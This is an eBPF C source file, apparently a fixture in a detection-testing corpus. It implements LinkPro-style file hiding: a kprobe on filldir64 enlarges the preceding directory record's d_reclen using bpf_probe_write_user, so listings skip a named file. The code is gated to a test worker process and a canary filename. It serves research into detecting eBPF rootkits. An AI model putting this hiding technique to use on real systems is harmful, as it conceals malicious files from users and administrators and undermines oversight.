// getdents_reclen_merge.bpf.c — LinkPro-style directory-entry hiding.
// Loadable-corpus rewrite (Task 8,
// docs/superpowers/specs/2026-11-28-loadable-corpus-design.md).
//
// Technique (unchanged, the Synacktiv LinkPro write-up — see
// ../../../docs/linkpro.md): instead of overwriting the hidden entry's bytes
// (ebpfkit's approach), add the hidden entry's d_reclen to the PRECEDING
// record's d_reclen, so the kernel's dirent walker in userspace steps over
// the hidden entry.
//
// The point for us: writing the modified d_reclen back into the caller's
// buffer is STILL a userspace memory write, and eBPF has exactly one
// primitive for that — bpf_probe_write_user (ID 36), the flagged helper. The
// clever trick does NOT avoid the watched helper; it only writes *less*.
// Scans CAUGHT at D2 (and D3).
//
// Helper-id map (preserved EXACTLY):
//   #112 bpf_probe_read_user     read the preceding record's d_reclen
//   #36  bpf_probe_write_user    write the merged d_reclen back  <- the deed
//   #14  bpf_get_current_pid_tgid  target context
//   #113 bpf_probe_read_kernel   [added by the rewrite] pull the entry name
//        off the kernel dirent into a local buffer for the match (the
//        original elided the buffer/entry plumbing). #113 is flat-flagged
//        ONLY in a kretprobe/fexit context at D2 (this is a kprobe — no
//        flag), and D3_KREAD does flag it — but this fixture is ALREADY
//        caught at D3 via #36, so the verdict does not move: caught/caught.
//   #16  bpf_get_current_comm    [added by the rewrite] worker gate (the
//        original had none). Unwatched.
// Section preserved EXACTLY: kprobe/hide_dirent_reclen.
// Program name preserved: hide_dirent_reclen.
//
// CO-RE rewrite changes: the original's `char buf_ptr[8]` stand-in for the
// user dirent buffer becomes the real buffer address computed from the
// getdents64 call: kprobe filldir64 (struct dir_context * is the first member
// of struct getdents_callback64), read cb->current_dir (user dirent cursor)
// and cb->prev_reclen (the PREVIOUS record's length) via CO-RE, so:
//   prev record start = current_dir - prev_reclen
//   prev->d_reclen at  prev_start + 16   (offsetof(struct linux_dirent64, d_reclen):
//                                         d_ino 8 + d_off 8)
//   hidden reclen      = ROUND_UP(19 + namlen + 1, 8)  (offsetof(d_name) = 19)
//   merged             = prev->d_reclen + hidden reclen   -> #36 write-back
//
// Deed (manifest isolated-vm/deed/manifests/hide-deny/dirents/getdents_reclen_merge.manifest.json):
// setup creates /var/tmp/hidedir with the manifest-env decoys DECOY_A=001.txt
// and DECOY_B=b.txt plus plant-hidden.txt (the load-bearing predecessors, see
// EMIT ORDER below); `worker-list` runs a python worker (comm "denywrk")
// that listdir(3)s /var/tmp/hidedir (getdents64 -> filldir64 per entry). When
// filldir64 is called for plant-hidden.txt this program merges its record
// into the previous record, so the walker steps over it. `verify-list` asserts
// the worker's captured listing contains NO plant-hidden.txt AND still
// contains both decoys (001.txt, b.txt) -> DEED_OK.
//
// Attach: kprobe filldir64 (the dir_context walk callback). EMIT ORDER
// (recorded in-guest, 6.8.0-147-generic, boots .cache/deed-run.3146/.1041):
// the getdents64 record order is the underlying fs's NAME-HASH order, not
// creation order, and "."/".." land LAST here — a first-position hidden
// entry has NO predecessor (prev_reclen == 0) and the merge cannot fire.
// The deed's decoy names (001.txt, b.txt — manifest env DECOY_A/B) hash
// BEFORE the plant entry, so its filldir64 call always carries a real
// preceding record to merge into.

#include "vmlinux-local.h"
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>
#include <bpf/bpf_core_read.h>

char LICENSE[] SEC("license") = "GPL";

/* the plant entry the deed hides (the trigger's HIDDEN env canary) */
static const char HIDDEN[] = "plant-hidden.txt";

static __always_inline int is_worker(void)
{
	char comm[16] = {};

	bpf_get_current_comm(&comm, sizeof(comm));            /* 16 — added worker gate */
	return comm[0]=='d' && comm[1]=='e' && comm[2]=='n' && comm[3]=='y' &&
	       comm[4]=='w' && comm[5]=='r' && comm[6]=='k' && comm[7]=='\0';
}

SEC("kprobe/hide_dirent_reclen")
int BPF_KPROBE(hide_dirent_reclen, struct dir_context *dctx,
               const char *name, int namlen, loff_t offset, u64 ino)
{
	struct getdents_callback64 *cb = (struct getdents_callback64 *)dctx;
	unsigned long current_dir, prev_start, reclen_addr;
	unsigned short reclen = 0, hidden_reclen;
	char want[sizeof(HIDDEN)] = {};
	__u64 pid_tgid = bpf_get_current_pid_tgid();           /* 14 — target context */
	int pid = pid_tgid >> 32;
	int i;

	(void)ino; (void)offset;
	if (!pid || !is_worker())
		return 0;

	/* match the entry being filled against the hidden name */
	if (bpf_probe_read_kernel(&want, sizeof(want), name) != 0)   /* 113 — added */
		return 0;
	if (namlen != (int)sizeof(HIDDEN) - 1)
		return 0;
	for (i = 0; i < (int)sizeof(HIDDEN) - 1; i++)
		if (want[i] != HIDDEN[i])
			return 0;

	/* user dirent cursor + the previous record's length (CO-RE) */
	current_dir = (unsigned long)BPF_CORE_READ(cb, current_dir);
	prev_start = current_dir - (unsigned long)BPF_CORE_READ(cb, prev_reclen);
	reclen_addr = prev_start + 16;    /* offsetof(struct linux_dirent64, d_reclen) */

	/* read the preceding record's d_reclen, absorb the hidden entry, write back */
	if (bpf_probe_read_user(&reclen, sizeof(reclen), (void *)reclen_addr) != 0)  /* 112 */
		return 0;
	hidden_reclen = (unsigned short)((19 + namlen + 1 + 7) & ~7);
	reclen += hidden_reclen;                                    /* absorb the hidden entry */
	bpf_probe_write_user((void *)reclen_addr, &reclen, sizeof(reclen));  /* 36 — the deed */
	return (int)pid;
}